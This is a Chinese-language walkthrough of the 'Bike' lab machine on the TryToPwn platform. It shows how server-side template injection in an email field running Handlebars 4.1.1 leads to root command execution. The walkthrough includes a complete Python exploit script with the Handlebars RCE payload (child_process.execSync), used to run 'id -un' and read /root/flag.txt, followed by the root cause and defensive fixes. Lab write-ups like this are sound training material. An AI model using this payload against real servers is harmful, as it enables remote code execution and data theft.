# Bike：一个邮件输入框，如何拿到 root Flag？

打开 Bike 靶机，眼前只有一个还没正式上线的网站和一个邮箱输入框。没有登录页面，也没有明显的上传功能。我们的目标是从这个简单的入口找到突破口，最终读取目标机器上的 Flag。

本文按实际做题顺序走一遍：**先看开放了什么服务，再尝试网页功能，发现异常后利用漏洞，最后再解释漏洞原理。** 目标地址以 TryToPwn 平台分配的 IP 为准。

## 1. 启动靶机，先看看开放了什么

在 TryToPwn 启动 Bike，等待靶机就绪。打开攻击机终端，把下面的 `<IP>` 替换成靶机 IP。

```bash
nmap -sV -p- <IP>
```

这一步先回答两个问题：哪些端口开放？分别是什么服务？Bike 当前环境开放 HTTP（80）和 SSH（22）。SSH 虽然存在，但本题的突破口在网页，因此先访问：

```text
http://<IP>/
```

页面上有一个邮箱输入框，提示可以留下邮箱，等网站上线后收到通知。

面对这种简单页面，不要急着寻找复杂工具。先正常使用一次：输入 `test@example.com` 并提交。页面会把刚刚输入的邮箱显示出来。现在我们知道，**表单提交的内容会进入服务器的页面生成流程**。

## 2. 试探输入框：服务器会不会把内容当成代码？

先用 `curl` 重放刚才的操作：

```bash
curl -i -X POST "http://<IP>/" --data-urlencode 'email=test@example.com'
```

接下来把邮箱换成一段模板表达式：

```bash
curl -i -X POST "http://<IP>/" --data-urlencode 'email={{7*7}}'
```

这里的 `{{7*7}}` 是常见的模板探针，不是要真的注册邮箱。我们关心的是服务器如何处理这串特殊字符。

在 Bike 使用的 Handlebars 模板引擎中，`{{7*7}}` **不会像某些其他模板引擎那样计算出 49**。这段内容可能触发模板解析异常。当前靶机的错误处理代码会将异常堆栈返回给客户端，因此可以留意响应中是否出现 `handlebars`、`compiler` 等字样。

如果你看到了这些信息，说明输入很可能进入了模板编译过程。接下来尝试利用 Handlebars 旧版本的模板注入问题，而不是继续盲猜邮箱格式。

## 3. 利用漏洞：让服务器执行一条命令

先不要急着读 Flag。最简单的验证方式是让服务器执行：

```bash
id -un
```

它只会显示当前执行命令的用户名，适合用来判断我们是否真的获得了命令执行能力。

Bike 的利用载荷比较长，涉及 Handlebars 的 `with`、`lookup` 和函数调用。手动在浏览器输入容易出错。下面用一个 Python 脚本完成发送过程。将代码保存为 `bike.py`：

```python
import sys
import html
import urllib.parse
import urllib.request

def payload(command):
    expression = (
        "process.mainModule.require('child_process').execSync("
        + repr(command) + ")"
    )
    return '''{{{{#with "s" as |string|}}}}
  {{{{#with "e"}}}}
    {{{{#with split as |conslist|}}}}
      {{{{this.pop}}}}
      {{{{this.push (lookup string.sub "constructor")}}}}
      {{{{this.pop}}}}
      {{{{#with string.split as |codelist|}}}}
        {{{{this.pop}}}}
        {{{{this.push "return {expression};"}}}}
        {{{{this.pop}}}}
        {{{{#each conslist}}}}
          {{{{#with (string.sub.apply 0 codelist)}}}}
            {{{{this}}}}
          {{{{/with}}}}
        {{{{/each}}}}
      {{{{/with}}}}
    {{{{/with}}}}
  {{{{/with}}}}
{{{{/with}}}}'''.format(expression=expression)

def run(url, command):
    data = urllib.parse.urlencode({"email": payload(command)}).encode()
    req = urllib.request.Request(url.rstrip("/") + "/", data=data, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=10) as response:
            print("HTTP:", response.status)
            print(html.unescape(response.read().decode("utf-8", "replace")))
    except urllib.error.HTTPError as error:
        print("HTTP:", error.code)
        print(error.read().decode("utf-8", "replace"))

if len(sys.argv) != 2:
    raise SystemExit("用法: python3 bike.py http://<IP>")

run(sys.argv[1], "id -un")
```

运行：

```bash
python3 bike.py http://<IP>
```

查看响应中的命令输出。如果成功出现 `root`，说明服务器执行了我们的命令，而且执行身份是 root。注意：这里的 `root` 是预期验证结果，不是本文重新运行靶机得到的截图。

如果返回 500，先检查目标地址、请求是否到达 `POST /`、代码是否完整复制，以及目标是否仍使用对应的旧版 Handlebars。

## 4. 读取 Flag

既然已经能执行命令，下一步就是找到题目要求的 Flag。当前 Bike 重建环境将目标文件放在 `/root/flag.txt`。

把脚本最后一行：

```python
run(sys.argv[1], "id -un")
```

改成：

```python
run(sys.argv[1], "cat /root/flag.txt")
```

再次运行：

```bash
python3 bike.py http://<IP>
```

成功时，响应页面会包含命令输出。找到 Flag 后，把它提交到 TryToPwn 对应题目的答案框即可。这里不公开 Flag 的实际值，避免影响练习体验。

至此，我们从一个普通邮箱输入框走到了服务器命令执行，没有通过 SSH 登录，也没有单独的本地提权步骤。

## 5. 回头看：为什么邮箱输入框能执行命令？

现在已经走过攻击流程，再来看原因就容易理解了。

正常情况下，网页模板应该是固定的，用户输入只是填入模板的数据。例如：

```javascript
const template = handlebars.compile(
  "<p>We will contact you at: {{email}}</p>"
);
const html = template({ email: userInput });
```

但 Bike 的处理方式相反：它先把用户输入拼接进 HTML 字符串，**然后才调用 `handlebars.compile()`**。这意味着用户输入中的 `{{...}}` 也会被模板引擎当作指令解析。

这类问题叫 **服务端模板注入（SSTI）**。这里还需要第二个条件：Bike 使用的 Handlebars 4.1.1 存在危险对象访问问题。利用载荷通过 `lookup` 接触到 JavaScript 的 `Function` 构造器，再借助 Node.js 的模块加载能力调用 `child_process`，最终执行系统命令。

为什么直接拿到了 root？因为当前 Bike 的 Web 服务进程就是以 root 身份启动的。漏洞获得的是 **Web 进程已有的权限**，并不是模板注入自动拥有 root 权限。如果同一个应用以低权限账户运行，命令执行的权限边界也会不同。

## 6. 做完这台靶机，应该记住什么？

Bike 的重点不是背下那一大段 Handlebars payload，而是学会一种排查顺序：

1. **先用正常输入理解页面功能。** 只有知道输入如何被处理，才知道往哪里测试。
2. **再用小探针判断漏洞类型。** 不同模板引擎的语法不一样，不能看到 `{{...}}` 就期待 `49`。
3. **先用无害命令确认执行能力。** 确认身份与权限，再完成题目目标。
4. **最后理解根因。** 不可信数据进入模板源码，加上旧版组件的危险对象访问行为，才形成了这条攻击链。

从防御角度看，修复应当包括：将用户输入作为模板数据而不是模板源码、升级 Handlebars、避免向用户暴露异常堆栈，以及让 Web 服务以低权限账户运行。

想亲自走一遍，可以在 [TryToPwn](https://trytopwn.com/) 中启动 Bike 靶机。建议先自己完成前两步，再回来看后面的利用过程。

---

*参考：Handlebars 安全公告 [GHSA-q42p-pg8m-cqh6](https://github.com/advisories/GHSA-q42p-pg8m-cqh6)。本文针对 TryToPwn 的 Bike 重建环境，未将原版 HTB 的环境差异当作已验证事实。*
